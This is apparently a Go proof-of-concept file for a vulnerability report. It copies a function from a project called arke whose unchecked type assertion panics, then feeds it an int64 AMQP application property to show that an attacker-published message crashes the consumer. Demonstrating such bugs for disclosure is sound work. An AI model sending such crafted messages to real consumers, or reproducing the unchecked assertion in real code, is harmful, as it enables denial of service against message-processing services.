// PoC: unchecked type assertion panic in arke's fromStreamHeaders
// (internal/provider/connectors/amqp091/streamhelpers.go:91-97).
//
// AMQP 1.0 application properties may legally be int64, bool, double,
// UUID, binary, timestamp, symbol, etc. The rabbitmq-stream-go-client
// decodes them into the corresponding Go types. A publisher that sets a
// non-string application property crashes arke's consumer callback.
package main

import "fmt"

// --- exact copy of production fromStreamHeaders ---
func fromStreamHeaders(orig map[string]interface{}) map[string]string {
	sMap := make(map[string]string)
	for key, value := range orig {
		sMap[key] = value.(string) // PANICS on non-string values
	}
	return sMap
}

// --- end copy ---

func main() {
	defer func() {
		if r := recover(); r != nil {
			fmt.Printf("process-level panic reached: %v\n", r)
		}
	}()

	// Simulates message.ApplicationProperties as decoded by the
	// rabbitmq-stream-go-client from an attacker-published message.
	props := map[string]interface{}{
		"Transfer-Encoding": "gzip",
		"x-some-counter":    int64(42), // legal AMQP 1.0 'long'
	}
	_ = fromStreamHeaders(props)
	fmt.Println("no panic (unexpected)")
}
